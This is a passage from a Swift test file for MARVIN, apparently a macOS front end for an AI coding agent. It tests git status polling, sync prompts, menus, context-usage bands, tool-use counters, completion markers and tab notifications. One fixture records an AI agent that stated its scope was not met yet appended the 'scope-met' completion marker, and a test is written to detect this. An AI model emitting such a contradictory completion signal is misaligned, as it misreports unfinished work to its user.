        runner.expect(git.count >= 28 && git.count <= 31, "\(git.count) readings in a minute")
        let files = readings((0..<600).map { (TimeInterval($0) / 10, .files) }, until: 60)
        runner.expect(files.count == 3 && files[0] <= 15, "\(files)")
    }
    runner.test("never two at once: what changes during a slow reading is read after it") {
        runner.expect(readings([(1, .index), (3, .index)], long: 10, until: 40), equals: [1.5, 11.5], "one after the other")
        let slow = readings((0..<600).map { (TimeInterval($0) / 10, .index) }, long: 5, until: 60)
        runner.expect(zip(slow, slow.dropFirst()).allSatisfy { $1 - $0 >= 5 } && slow.count >= 11, "constant events do not starve it: \(slow)")
    }
    runner.test("hidden it remembers, shown it reads") {
        var pace = CheckoutPace(isVisible: false)
        pace.changed([.refs, .files], at: at(1))
        runner.expect(pace.due == nil, "hidden")
        pace.isVisible = true
        runner.expect((pace.due ?? .distantFuture) <= at(1.5), "shown")
        runner.expect(pace.start(at: at(9)), equals: [.refs, .files], "it knows what about")
        runner.expect(pace.due == nil && pace.unread.isEmpty, "and is done")
    }
    runner.test("a failed reading comes again by itself; a click does not wait for it") {
        var pace = CheckoutPace(isVisible: true)
        pace.ask(for: .everything)
        let about = pace.start(at: at(0))
        pace.finish(missed: about, at: at(1))
        runner.expect(pace.due, equals: at(16), "tried again")
        pace.ask(for: .index)
        runner.expect((pace.due ?? .distantFuture) < at(0), "now")
        runner.expect(pace.start(at: at(2)), equals: .everything, "with what was missed")
        pace.finish(at: at(3))
        runner.expect(pace.due == nil, "and is done")
    }
}

runner.suite("source control: what is shown, committed and said") {
    runner.test("Stage All & Commit takes the listed files and no other") {
        let shown = ["a.txt", "old name.txt", "new/"]
        runner.expect(ShownState.covers(staged: ["a.txt", "new/x.txt", "new/deep/y.txt"], shown: shown), "listed, and what is in a listed folder")
        runner.expect(ShownState.covers(staged: [], shown: shown), "less than listed")
        runner.expect(!ShownState.covers(staged: ["a.txt", "b.txt"], shown: shown), "a file that came later")
        runner.expect(!ShownState.covers(staged: ["newer.txt"], shown: shown), "not a folder's name alone")
        runner.expect(!ShownState.covers(staged: ["a.txt/x"], shown: shown), "a file is no folder")
    }
    runner.test("Sync asks before it pushes, and says why it cannot start") {
        func plan(_ ahead: Int, branch: String? = "main", upstream: String? = "origin/main", changes: Bool = false) -> SyncPlan {
            SyncPlan(branch: branch, upstream: upstream, ahead: ahead, hasChanges: changes)
        }
        func title(_ plan: SyncPlan) -> String? { if case .ask(let text) = plan { return text.title } else { return nil } }
        runner.expect(title(plan(71)), equals: "Push 71 commits of main to origin?", "the number, the branch and the remote")
        runner.expect(title(plan(1)), equals: "Push 1 commit of main to origin?", "one")
        runner.expect(plan(0), equals: .pullOnly, "nothing to push, nothing to ask")
        for ahead in [0, 71] {
            guard case .refused(let why) = plan(ahead, changes: true) else { runner.expect(false, "with changes, \(ahead) ahead"); continue }
            runner.expect(why.contains("uncommitted changes"), why)
        }
        if case .refused = plan(3, upstream: nil) {} else { runner.expect(false, "no upstream") }
        if case .refused = plan(3, branch: nil) {} else { runner.expect(false, "no branch") }
        // The push goes to the branch of the same name on origin, whatever was counted against.
        guard case .ask(let text) = plan(2, branch: "mine", upstream: "origin/main") else { return runner.expect(false, "another upstream") }
        runner.expect(text.message.contains("origin/main") && text.message.contains("origin/mine"), text.message)
        runner.expect(text.confirmLabel, equals: "Push", "the button")
    }
    runner.test("what git has open is named") {
        for name in ["merge", "rebase", "cherry-pick", "revert", "bisect"] {
            runner.expect(ShownState.says(operation: name)?.contains(name) == true, name)
        }
        runner.expect(ShownState.says(operation: "am")?.contains("git am") == true, "am")
        runner.expect(ShownState.says(operation: nil) == nil, "nothing open, nothing said")
    }
    runner.test("Sync says what it moves") {
        runner.expect(ShownState.syncLabel(behind: 2, ahead: 71), equals: "Sync 2↓ 71↑", "both")
        runner.expect(ShownState.syncLabel(behind: 0, ahead: 71), equals: "Sync 71↑", "ahead")
        runner.expect(ShownState.syncLabel(behind: 0, ahead: 0), equals: "Sync", "level")
    }
    runner.test("the branch you are on comes first, and a slash makes no remote branch") {
        func names(_ refs: [String], _ remote: [String], _ current: String?) -> [GraphRef] { GraphRef.ordered(refs, remote: remote, current: current) }
        runner.expect(names(["HEAD", "feature/x", "main", "tag: v1", "origin/main"], ["origin/main"], "main"),
                      equals: [GraphRef("main", .current), GraphRef("feature/x", .branch), GraphRef("v1", .tag), GraphRef("origin/main", .remote)], "HEAD is the current branch")
        runner.expect(names(["HEAD", "main"], [], nil), equals: [GraphRef("HEAD", .detached), GraphRef("main", .branch)], "no branch checked out")
        runner.expect(names(["refs/stash"], [], "main"), equals: [GraphRef("stash", .stash)], "stash")
    }
}

runner.suite("menu placement (R2-17)") {
    func item(_ id: String) -> MenuPlacement.Item? { MenuPlacement.item(id) }

    runner.test("Check for Updates is in the app menu, not Window") {
        runner.expect(item("help.checkUpdates")?.menu, equals: "MARVIN", "app menu")
        runner.expect(item("help.checkUpdates")?.previousMenu, equals: "Window", "recorded as moved from Window")
    }
    runner.test("Keyboard Shortcuts and diagnostics are in Help, and ⌘/ still works") {
        runner.expect(item("help.shortcuts")?.menu, equals: "Help", "shortcuts sheet")
        runner.expect(item("help.shortcuts")?.shortcut, equals: "⌘/", "same key")
        runner.expect(item("help.copyDiagnostics")?.menu, equals: "Help", "diagnostics")
    }
    runner.test("session stepping sits in Window with the keys it had") {
        runner.expect(item("file.previousSession")?.menu, equals: "Window", "previous")
        runner.expect(item("file.previousSession")?.shortcut, equals: "⇧⌘[", "previous key kept")
        runner.expect(item("file.nextSession")?.shortcut, equals: "⇧⌘]", "next key kept")
        runner.expect(item("go.nextTabNeedingMe")?.menu, equals: "Window", "out of the code-navigation Go menu")
        runner.expect(item("go.nextTabNeedingMe")?.shortcut, equals: "⌥⌘]", "key kept")
    }
    runner.test("Show MARVIN gets ⌘0 and no other command has it") {
        runner.expect(item("window.showMarvin")?.shortcut, equals: "⌘0", "main-window key")
        let keys = MenuPlacement.table.compactMap(\.shortcut)
        runner.expect(Set(keys).count, equals: keys.count, "no two placed commands share a key")
    }
    runner.test("every placed item names a menu the registry can render") {
        let known: Set<String> = ["MARVIN", "File", "Edit", "Selection", "View", "Go", "Run", "Terminal", "Window", "Help"]
        for i in MenuPlacement.table { runner.expect(known.contains(i.menu), "\(i.id) -> \(i.menu)") }
    }
}

runner.suite("source control tree label (R2-12)") {
    runner.test("a worktree tab: the pane says it shows the project, not the tab's tree") {
        let l = SourceControlTreeLabel.make(
            projectBranch: "feature/next", tabTitle: "T54 cleanup", tabIsWorktree: true, tabBranch: "marvin/tab/t54")
        runner.expect(l.kind, equals: .otherTree, "kind")
        runner.expect(l.headline, equals: "Project checkout, not the selected tab", "headline")
        runner.expect((l.detail ?? "").contains("T54 cleanup"), "names the tab")
        runner.expect((l.detail ?? "").contains("marvin/tab/t54"), "names the tab's branch")
        runner.expect((l.detail ?? "").contains("feature/next"), "names the project's branch")
        runner.expect(l.commitHelp.contains("feature/next"), "commit help names the branch it commits on")
        runner.expect(l.commitHelp.contains("not in the selected tab's worktree"), "and says what it does not touch")
    }
    runner.test("a shared-checkout tab or no tab: the same tree, nothing to warn about") {
        let shared = SourceControlTreeLabel.make(projectBranch: "main", tabTitle: "Chat", tabIsWorktree: false, tabBranch: nil)
        runner.expect(shared.kind, equals: .sameTree, "shared")
        runner.expect(shared.headline, equals: "Project checkout", "headline")
        let none = SourceControlTreeLabel.make(projectBranch: "main", tabTitle: nil, tabIsWorktree: false, tabBranch: nil)
        runner.expect(none.detail == nil, "no tab, no sentence about it")
    }
    runner.test("an untitled worktree tab and a detached HEAD still read") {
        let l = SourceControlTreeLabel.make(projectBranch: nil, tabTitle: "  ", tabIsWorktree: true, tabBranch: nil)
        runner.expect((l.detail ?? "").hasPrefix("The selected tab works in its own worktree."), "fallback name")
        runner.expect(l.commitHelp.contains("(detached)"), "detached HEAD named")
    }
}

runner.suite("skill row description (R2-15)") {
    runner.test("a real description is shown as is") {
        let d = SkillRowDescription.display("  Make PDFs.  ")
        runner.expect(d.text, equals: "Make PDFs.", "trimmed")
        runner.expect(!d.isPlaceholder, "not a placeholder")
    }
    runner.test("nothing, whitespace, or a bare block-scalar marker shows the neutral placeholder") {
        for raw in ["", "   ", ">", "|", ">-", "|-", ">+"] {
            let d = SkillRowDescription.display(raw)
            runner.expect(d.isPlaceholder, "'\(raw)' is a placeholder")
            runner.expect(d.text, equals: "No description", "text for '\(raw)'")
        }
    }
    runner.test("a description that merely starts with > is not a marker") {
        runner.expect(!SkillRowDescription.display(">> redirects stdout").isPlaceholder, "real text")
    }
}

// MARK: - context-band (ADR-0022 §2)
//
// Pin the four-band ramp boundaries. Tuned for Sonnet 4.x's 200K
// window and the user's reported pain point at ~145K.

runner.suite("context-band") {
    runner.test("band boundaries — 40K / 80K / 140K") {
        runner.expect(ContextUsageReader.band(forTokens: 0) == .healthy, "0 → healthy")
        runner.expect(ContextUsageReader.band(forTokens: 39_999) == .healthy, "39_999 → healthy")
        runner.expect(ContextUsageReader.band(forTokens: 40_000) == .climbing, "40_000 → climbing")
        runner.expect(ContextUsageReader.band(forTokens: 79_999) == .climbing, "79_999 → climbing")
        runner.expect(ContextUsageReader.band(forTokens: 80_000) == .high, "80_000 → high")
        runner.expect(ContextUsageReader.band(forTokens: 139_999) == .high, "139_999 → high")
        runner.expect(ContextUsageReader.band(forTokens: 140_000) == .critical, "140_000 → critical")
        runner.expect(ContextUsageReader.band(forTokens: 200_000) == .critical, "200_000 → critical")
    }

    runner.test("window-relative band scales to the model's window") {
        // 200K window — fractions land on the legacy 40K/80K/140K marks.
        runner.expect(ContextUsageReader.band(forTokens: 39_999, window: 200_000) == .healthy, "200K: 39_999 → healthy")
        runner.expect(ContextUsageReader.band(forTokens: 80_000, window: 200_000) == .high, "200K: 80_000 → high")
        runner.expect(ContextUsageReader.band(forTokens: 140_000, window: 200_000) == .critical, "200K: 140_000 → critical")
        // 1M window — 140K is now only 14%, comfortably healthy.
        runner.expect(ContextUsageReader.band(forTokens: 140_000, window: 1_000_000) == .healthy, "1M: 140_000 → healthy")
        runner.expect(ContextUsageReader.band(forTokens: 450_000, window: 1_000_000) == .high, "1M: 450K → high")
        runner.expect(ContextUsageReader.band(forTokens: 750_000, window: 1_000_000) == .critical, "1M: 750K → critical")
        // Degenerate window falls back to 200K.
        runner.expect(ContextUsageReader.band(forTokens: 150_000, window: 0) == .critical, "0 window → 200K fallback")
    }

    runner.test("contextWindow resolves the [1m] marker") {
        runner.expect(ContextUsageReader.contextWindow(forModelId: "claude-opus-4-8[1m]") == 1_000_000, "[1m] → 1M")
        runner.expect(ContextUsageReader.contextWindow(forModelId: "claude-opus-4-6") == 200_000, "plain → 200K")
        runner.expect(ContextUsageReader.contextWindow(forModelId: nil) == 200_000, "nil → 200K")
    }

    runner.test("band hint copy is stable") {
        runner.expect(ContextBand.healthy.hint, equals: "Context healthy", "healthy hint")
        runner.expect(ContextBand.climbing.hint, equals: "Climbing — long sessions slow", "climbing hint")
        runner.expect(ContextBand.high.hint, equals: "High — decisions getting slow", "high hint")
        runner.expect(ContextBand.critical.hint, equals: "Approaching limit — start a new session", "critical hint")
    }
}

// MARK: - tool-use-counter (2026-05-27 graphify-drift audit)
//
// Pin the cli.event parser and the band classifier. The audit found
// that MARVIN was treating `graph_search` as a fancier grep and
// bypassing the rest of the graphify protocol, producing ~7:1 file-ops
// to graph-ops drift across a week of sessions. This chip surfaces
// that ratio live; the band thresholds are tuned for the observed
// drift profile.

runner.suite("tool-use-counter-parse") {
    runner.test("non-assistant events return zero delta") {
        let json = #"{"type":"system","subtype":"init","session_id":"s1"}"#
        let delta = ToolUseCounter.deltaForCliEvent(Data(json.utf8))
        runner.expect(delta, equals: ToolUseCounts(), "system event → zero delta")
    }

    runner.test("graph_summary counts in both totals") {
        let json = #"""
        {"type":"assistant","message":{"content":[
          {"type":"tool_use","name":"mcp__marvin-graph__graph_summary","id":"a"}
        ]}}
        """#
        let delta = ToolUseCounter.deltaForCliEvent(Data(json.utf8))
        runner.expect(delta.graphCalls, equals: 1, "counts toward graph total")
        runner.expect(delta.fileReadCalls, equals: 0, "not a file read")
    }

    runner.test("graph_search counts as graph but NOT as summary") {
        let json = #"""
        {"type":"assistant","message":{"content":[
          {"type":"tool_use","name":"mcp__marvin-graph__graph_search","id":"a"}
        ]}}
        """#
        let delta = ToolUseCounter.deltaForCliEvent(Data(json.utf8))
        runner.expect(delta.graphCalls, equals: 1, "graph_search is a graph call")
    }

    runner.test("Read/Grep/Glob count as file reads") {
        let json = #"""
        {"type":"assistant","message":{"content":[
          {"type":"tool_use","name":"Read","id":"a"},
          {"type":"tool_use","name":"Grep","id":"b"},
          {"type":"tool_use","name":"Glob","id":"c"}
        ]}}
        """#
        let delta = ToolUseCounter.deltaForCliEvent(Data(json.utf8))
        runner.expect(delta.fileReadCalls, equals: 3, "all three count")
        runner.expect(delta.graphCalls, equals: 0, "none are graph calls")
    }

    runner.test("Bash / Edit / Write do NOT count") {
        let json = #"""
        {"type":"assistant","message":{"content":[
          {"type":"tool_use","name":"Bash","id":"a"},
          {"type":"tool_use","name":"Edit","id":"b"},
          {"type":"tool_use","name":"Write","id":"c"}
        ]}}
        """#
        let delta = ToolUseCounter.deltaForCliEvent(Data(json.utf8))
        runner.expect(delta, equals: ToolUseCounts(), "mutators are off-axis for this chip")
    }
}

runner.suite("tool-use-counter-band") {
    runner.test("low totals → idle") {
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 1, fileReadCalls: 2))
        runner.expect(band == .idle, "3 total → idle")
    }

    runner.test("balanced ratio → healthy") {
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 5, fileReadCalls: 10))
        runner.expect(band == .healthy, "2:1 file:graph with orient → healthy")
    }

    runner.test("ratio above 4:1 → drifting") {
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 2, fileReadCalls: 12))
        runner.expect(band == .drifting, "6:1 file:graph → drifting")
    }

    runner.test("ratio above 8:1 → critical") {
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 2, fileReadCalls: 20))
        runner.expect(band == .critical, "10:1 file:graph → critical")
    }

    runner.test("graph calls without graph_summary → healthy") {
        for (graph, reads) in [(5, 10), (8, 20)] {
            let band = ToolUseCounter.band(ToolUseCounts(graphCalls: graph, fileReadCalls: reads))
            runner.expect(band == .healthy, "\(reads) reads, \(graph) graph calls, no summary → healthy")
        }
    }

    runner.test("no graph call after many reads → critical") {
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 0, fileReadCalls: 12))
        runner.expect(band == .critical, "12 reads and the graph never asked → critical")
    }

    runner.test("zero graph calls but reads under 10 → idle / healthy") {
        // Edge case: a turn with 4 reads and 0 graph calls is below the
        // "idle" floor (< 5 total) so we don't flag it.
        let band = ToolUseCounter.band(ToolUseCounts(graphCalls: 0, fileReadCalls: 4))
        runner.expect(band == .idle, "below total floor → idle, no signal")
    }
}

// MARK: - scope-met (ADR-0022 §3)
//
// Pin the Scope-met sentinel detector. The personality emits an
// HTML-comment marker on every real-work turn close so the chat UI
// can render the session-hygiene chip strip reliably regardless of
// personality wording drift. Detection is substring match — the
// sentinel string is unique enough that an accidental occurrence in
// normal prose is essentially impossible.

runner.suite("scope-met") {
    runner.test("sentinel is detected in canonical Phase-7 close") {
        let text = """
        **Scope met:**
        - Wired the X handler
        - Added the Y test

        Anything else, or should I stop?
        <!-- marvin:scope-met -->
        """
        runner.expect(ScopeMetDetector.isPresent(in: text), "canonical close detected")
    }

    runner.test("plain prose does NOT match") {
        let text = """
        I think we should next address scope but I'm not sure
        what you mean by met.
        """
        runner.expect(!ScopeMetDetector.isPresent(in: text), "false positive guard")
    }

    runner.test("sentinel survives leading/trailing whitespace") {
        let text = "   \n\n<!-- marvin:scope-met -->   \n  "
        runner.expect(ScopeMetDetector.isPresent(in: text), "whitespace-tolerant")
    }

    runner.test("the sentinel is stripped from what is displayed, and only the sentinel") {
        let text = "**Scope met:** done. Anything else, or should I stop?\n\n<!-- marvin:scope-met -->"
        runner.expect(
            ScopeMetDetector.displayText(text),
            equals: "**Scope met:** done. Anything else, or should I stop?",
            "marker and the blank line before it are gone"
        )
        runner.expect(ScopeMetDetector.displayText("plain reply"), equals: "plain reply", "no sentinel: unchanged")
        runner.expect(
            ScopeMetDetector.displayText("a <!-- other comment --> b"),
            equals: "a <!-- other comment --> b",
            "other HTML comments are left alone"
        )
        let quoted = "End a turn with `<!-- marvin:scope-met -->` so the strip appears."
        runner.expect(ScopeMetDetector.displayText(quoted), equals: quoted, "a sentinel quoted mid-prose is not the marker")
        runner.expect(
            ScopeMetDetector.displayText("  \n<!-- marvin:scope-met -->  \n "),
            equals: "",
            "a message that is only the sentinel displays as empty"
        )
    }

    runner.test("a sentinel under a stated scope-not-met does NOT match") {
        // 2026-09-29: a tab ended "Scope is not met. Bullets 1 and 3 haven't
        // happened." and appended the sentinel anyway.
        let text = "Scope is not met. Bullets 1 and 3 haven't happened.\n\n<!-- marvin:scope-met -->"
        runner.expect(!ScopeMetDetector.isPresent(in: text), "not-met wins over the sentinel")
        let bold = "**Scope not met:** the IT never ran.\n<!-- marvin:scope-met -->"
        runner.expect(!ScopeMetDetector.isPresent(in: bold), "bold not-met lead")
        let isnt = "The scope isn't met yet: web screens remain.\n<!-- marvin:scope-met -->"
        runner.expect(!ScopeMetDetector.isPresent(in: isnt), "isn't met")
    }

    runner.test("summary extracts bullets joined with semicolons") {
        let text = """
        **Scope met:**
        - Wired the X handler
        - Added the Y test
        - Verified Z behaviour locally

        Anything else, or should I stop?
        <!-- marvin:scope-met -->
        """
        let summary = ScopeMetSummary.extract(from: text)
        runner.expect(summary.contains("Wired the X handler"), "first bullet")
        runner.expect(summary.contains("Added the Y test"), "second bullet")
        runner.expect(summary.contains("Verified Z behaviour locally"), "third bullet")
        runner.expect(summary.contains(";"), "bullets joined with semicolons")
    }

    runner.test("summary handles fast-path one-liner close") {
        let text = "scope met: dropped the dead exception clause"
        let summary = ScopeMetSummary.extract(from: text)
        runner.expect(!summary.isEmpty, "fallback path emits something")
        runner.expect(summary.contains("dropped the dead"), "preserves the message body")
    }

    runner.test("summary is prefixed with an ISO date") {
        let text = """
        **Scope met:**
        - Did the thing
        <!-- marvin:scope-met -->
        """
        let summary = ScopeMetSummary.extract(from: text)
        // YYYY-MM-DD prefix; we don't pin the exact date but check
        // shape (4 digits + dash + 2 + dash + 2).
        let prefix = String(summary.prefix(10))
        let parts = prefix.components(separatedBy: "-")
        runner.expect(parts.count == 3, "ISO-date shape")
        runner.expect(parts[0].count == 4, "year is 4 digits")
        runner.expect(parts[1].count == 2, "month is 2 digits")
        runner.expect(parts[2].count == 2, "day is 2 digits")
    }
}

runner.suite("DurationFormat") {
    runner.test("sub-second renders fractional") {
        runner.expect(DurationFormat.humanize(ms: 0), equals: "0.00s", "0ms")
        runner.expect(DurationFormat.humanize(ms: 420), equals: "0.42s", "420ms")
        runner.expect(DurationFormat.humanize(ms: 999), equals: "1s", "999ms rounds up")
    }

    runner.test("under a minute shows seconds only") {
        runner.expect(DurationFormat.humanize(ms: 1_000), equals: "1s", "1s exact")
        runner.expect(DurationFormat.humanize(ms: 12_300), equals: "12s", "12.3s rounds down")
        runner.expect(DurationFormat.humanize(ms: 12_500), equals: "13s", "12.5s rounds up")
        runner.expect(DurationFormat.humanize(ms: 59_499), equals: "59s", "just under 1m")
    }

    runner.test("under an hour shows m + s") {
        runner.expect(DurationFormat.humanize(ms: 60_000), equals: "1m 0s", "1m exact")
        runner.expect(DurationFormat.humanize(ms: 75_000), equals: "1m 15s", "1m 15s")
        runner.expect(DurationFormat.humanize(ms: 258_167), equals: "4m 18s", "the screenshot case")
        runner.expect(DurationFormat.humanize(ms: 3_599_000), equals: "59m 59s", "just under 1h")
    }

    runner.test("an hour and over shows h + m + s") {
        runner.expect(DurationFormat.humanize(ms: 3_600_000), equals: "1h 0m 0s", "1h exact")
        runner.expect(DurationFormat.humanize(ms: 630_885), equals: "10m 31s", "the original screenshot case")
        runner.expect(DurationFormat.humanize(ms: 7_290_000), equals: "2h 1m 30s", "2h 1m 30s")
        runner.expect(DurationFormat.humanize(ms: 90_061_000), equals: "25h 1m 1s", "longer than a day still renders")
    }

    runner.test("negative is clamped to zero") {
        runner.expect(DurationFormat.humanize(ms: -1), equals: "0.00s", "-1ms → 0.00s")
        runner.expect(DurationFormat.humanize(ms: -5_000), equals: "0.00s", "-5s → 0.00s")
    }
}

// Fixed zone so the assertions don't depend on the test machine's TZ.
private let utc = TimeZone(identifier: "UTC")!

runner.suite("ClockFormat") {
    runner.test("ISO with fractional seconds renders HH:mm:ss") {
        runner.expect(ClockFormat.time(iso: "2026-07-16T17:45:40.123Z", timeZone: utc),
                      equals: "17:45:40", "Node toISOString() shape")
    }

    runner.test("ISO without fractional seconds also parses") {
        runner.expect(ClockFormat.time(iso: "2026-07-16T17:45:40Z", timeZone: utc),
                      equals: "17:45:40", "plain internet-date-time")
    }

    runner.test("zone offset is applied") {
        // 17:45:40Z is 20:45:40 in +03:00.
        let plus3 = TimeZone(secondsFromGMT: 3 * 3_600)!
        runner.expect(ClockFormat.time(iso: "2026-07-16T17:45:40Z", timeZone: plus3),
                      equals: "20:45:40", "shifted into +03:00")
    }

    runner.test("unparseable input returns nil (footer degrades to duration-only)") {
        runner.expect(ClockFormat.time(iso: "not-a-timestamp", timeZone: utc) == nil,
                      equals: true, "garbage → nil")
        runner.expect(ClockFormat.time(iso: "", timeZone: utc) == nil,
                      equals: true, "empty → nil")
    }
}

// MARK: - UX review N-01 / N-02 / F-01 / F-02 / F-03 (2026-11-24)

runner.suite("tab-notifications (N-01)") {
    let t0 = Date(timeIntervalSince1970: 3_000_000)
    func tab(_ id: String, _ state: SessionRowState, outcome: TurnOutcome? = nil, title: String? = nil) -> TabObservation {
        TabObservation(id: id, title: title ?? "tab \(id)", state: state, outcome: outcome)
    }
    func settle(_ p: inout TabNotificationPlanner, _ before: [TabObservation], _ after: [TabObservation],
                selected: String? = nil, frontmost: Bool = false) -> [TabNotification] {
        p.observe(before, now: t0)
        p.observe(after, now: t0.addingTimeInterval(0.1))
        return p.flush(now: t0.addingTimeInterval(3), current: after, selectedId: selected, appIsFrontmost: frontmost)
    }

    runner.test("a tab seen for the first time is a baseline, never an event") {
        var p = TabNotificationPlanner()
        p.observe([tab("a", .done), tab("b", .failed), tab("c", .interrupted)], now: t0)
        runner.expect(!p.hasPending, "nothing queued from the first look")
    }
    runner.test("a tab that was working and closed scope-met says so, by name") {
        var p = TabNotificationPlanner()
        let out = settle(&p, [tab("a", .working, title: "fix login")], [tab("a", .done, outcome: .completed, title: "fix login")])
        runner.expect(out.count, equals: 1, "one notification")
        runner.expect(out.first?.kind, equals: .finished, "kind")
        runner.expect(out.first?.title, equals: "fix login", "title is the tab")
        runner.expect(out.first?.body, equals: "Finished: scope met", "body")
        runner.expect(out.first?.tabIds, equals: ["a"], "the click target")
    }
    runner.test("a finished tab nobody has looked at yet (W-08 row state) is still announced as finished") {
        var p = TabNotificationPlanner()
        let out = settle(&p, [tab("a", .working, title: "fix login")], [tab("a", .finished, outcome: .completed, title: "fix login")])
        runner.expect(out.count, equals: 1, "the unreviewed-finished state does not swallow the notification")
        runner.expect(out.first?.kind, equals: .finished, "kind")
    }
    runner.test("a turn that ended without scope-met says it finished its turn") {
        var p = TabNotificationPlanner()
        let out = settle(&p, [tab("a", .working)], [tab("a", .idle, outcome: .completed)])
        runner.expect(out.first?.body, equals: "Finished its turn", "body")
    }
    runner.test("a turn the user stopped, or an idle tab with no outcome, is not a finish") {
        var p = TabNotificationPlanner()
        runner.expect(settle(&p, [tab("a", .working)], [tab("a", .idle, outcome: .cancelled)]).isEmpty, "stopped by the user")
        var q = TabNotificationPlanner()
        runner.expect(settle(&q, [tab("a", .working)], [tab("a", .idle)]).isEmpty, "no outcome")
        var r = TabNotificationPlanner()
        runner.expect(settle(&r, [tab("a", .working)], [tab("a", .waiting, outcome: .completed)]).isEmpty, "waiting on a job is not finished")
    }
    runner.test("failed and interrupted notify only for a tab seen working") {
        var p = TabNotificationPlanner()
        let f = settle(&p, [tab("a", .working, title: "T")], [tab("a", .failed, outcome: .error, title: "T")])
        runner.expect(f.first?.kind, equals: .failed, "failed kind")
        runner.expect(f.first?.body, equals: "Stopped with an error", "failed body")
        var q = TabNotificationPlanner()
        let i = settle(&q, [tab("a", .working, title: "T")], [tab("a", .interrupted, title: "T")])
        runner.expect(i.first?.kind, equals: .interrupted, "interrupted kind")
        runner.expect(i.first?.body, equals: "Cut off by a restart; open it to resume", "interrupted body")
        var r = TabNotificationPlanner()
        runner.expect(settle(&r, [tab("a", .idle)], [tab("a", .failed, outcome: .error)]).isEmpty, "an old failure arriving with the first snapshot")
    }
    runner.test("needs-you notifies on arrival, counts the items, and does not repeat as the count grows") {
        var p = TabNotificationPlanner()
        let a = settle(&p, [tab("a", .idle)], [tab("a", .needsYou(2))])
        runner.expect(a.first?.kind, equals: .needsYou, "kind")
        runner.expect(a.first?.body, equals: "2 things are waiting for your answer", "plural")
        var q = TabNotificationPlanner()
        runner.expect(settle(&q, [tab("a", .working)], [tab("a", .needsYou(1))]).first?.body, equals: "1 thing is waiting for your answer", "singular")
        var r = TabNotificationPlanner()
        runner.expect(settle(&r, [tab("a", .needsYou(1))], [tab("a", .needsYou(2))]).isEmpty, "1 to 2 is not a new event")
    }
    runner.test("what the supervisor answers does not need the user, until it leaves it, stops or takes too long") {
        func status(_ of: String) -> SupervisorStatus? {
            SupervisorStatus.decodeEnvelope(Data(#"{"status":{"revision":1,"mode":"shadow","autonomy":{},"run":"idle","queuedEvents":0,"health":"ok","watchedTabs":1,"openEscalations":0,"budget":{"capUsd":1,"spentUsd":0,"level":"ok"},"answersFor":\#(of)}}"#.utf8))
        }
        let start = SessionLedger.parseISO("2027-01-15T08:00:00.000Z")!
        // Each card is named after what the engine says it is handed over as.
        func entry(_ cards: [String], _ attention: String? = nil, since: String? = "2027-01-15T08:00:00.000Z") -> SessionEntry {
            var e = SessionEntry(id: "a")
            for c in cards {
                e.pendingConfirms[c] = PendingConfirmInfo(turnId: "t", toolUseId: c, toolName: "Bash", since: since, handedAs: c == "nobody" ? nil : c)
            }
            e.attention = attention.map { .init(kind: $0, excerpt: "Which one?", since: since) }
            return e
        }
        func holds(_ e: SessionEntry, _ of: String = #"{"a":["questions"]}"#, left: Bool = false, after: TimeInterval = 10) -> Bool {
            SupervisorHold.holds(e, status: status(of), left: left, now: start.addingTimeInterval(after))
        }
        let wire = try? JSONDecoder().decode(PendingConfirmInfo.self, from: Data(#"{"turnId":"t","toolUseId":"u","toolName":"Bash","handedAs":"confirms"}"#.utf8))
        runner.expect(wire?.handedAs, equals: "confirms", "the engine says it")
        let asks = entry(["questions"])
        runner.expect(holds(asks), "a question")
        runner.expect(holds(entry([], "prose-question"), #"{"a":["questions","closing"]}"#), "a question it ended its turn with")
        runner.expect(!holds(entry([], "prose-question")), "which a mandate from an older card leaves to the user")
        runner.expect(!holds(entry([], "chain-cap")), "a tab that restarted itself too often")
        runner.expect(!holds(entry([], "prose-question"), #"{"a":["confirms"]}"#), "questions are not handed over")
        runner.expect(!holds(entry(["questions", "confirms"])), "a command beside it")
        runner.expect(holds(entry(["questions", "confirms"]), #"{"a":["questions","confirms"]}"#), "both handed over")
        runner.expect(!holds(entry(["nobody"]), #"{"a":["questions","confirms","migrations","plans"]}"#), "a card the supervisor is never given, whatever is handed over")
        runner.expect(holds(entry(["migrations"]), #"{"a":["migrations"]}"#), "a migration, by its own mandate")
        runner.expect(!holds(entry(["migrations"]), #"{"a":["confirms"]}"#), "not by the one for ordinary cards")
        runner.expect(!holds(entry([])), "nothing waits")
        runner.expect(!holds(asks, #"{"b":["questions"]}"#), "another tab")
        runner.expect(!holds(asks, "{}"), "off, paused or stopped")
        runner.expect(!SupervisorHold.holds(asks, status: nil, left: false, now: start), "no word from the engine")
        runner.expect(!holds(asks, left: true), "left to the user")
        runner.expect(holds(asks, after: 299) && !holds(asks, after: 300), "too long")
        runner.expect(!holds(entry(["questions"], since: nil)), "nobody knows since when")

        runner.expect(SessionRowStateDeriver.derive(asks, withSupervisor: true), equals: .waiting, "it waits")
        runner.expect(SessionRowStateDeriver.derive(asks), equals: .needsYou(1), "it needs the user")
        runner.expect(SessionRowText.stateSentence(.waiting, asks, now: start), equals: "With the supervisor", "the row says for whom")
        var p = TabNotificationPlanner()
        runner.expect(settle(&p, [tab("a", .working)], [tab("a", .waiting)]).isEmpty, "not announced")
        var q = TabNotificationPlanner()
        runner.expect(settle(&q, [tab("a", .waiting)], [tab("a", .needsYou(1))]).first?.kind, equals: .needsYou, "announced when it is the user's")
    }
    runner.test("nothing is posted before the coalescing window has passed, then everything at once") {
        var p = TabNotificationPlanner()
        p.observe([tab("a", .working)], now: t0)
        p.observe([tab("a", .done, outcome: .completed)], now: t0.addingTimeInterval(0.2))
        runner.expect(p.hasPending, "queued")
        runner.expect(p.nextFlushDelay(now: t0.addingTimeInterval(0.2)) ?? -1, equals: 2.0, "waits the whole window from the first event")
        runner.expect(p.flush(now: t0.addingTimeInterval(1.0), current: [tab("a", .done, outcome: .completed)], selectedId: nil, appIsFrontmost: false).isEmpty, "too early")
        runner.expect(p.hasPending, "still queued")
        runner.expect(p.flush(now: t0.addingTimeInterval(2.3), current: [tab("a", .done, outcome: .completed)], selectedId: nil, appIsFrontmost: false).count, equals: 1, "due")
        runner.expect(!p.hasPending, "emptied")
    }
    runner.test("a burst of tabs finishing becomes one notification that names them") {
        var p = TabNotificationPlanner()
        let before = (1...3).map { tab("t\($0)", .working, title: "Tab \($0)") }
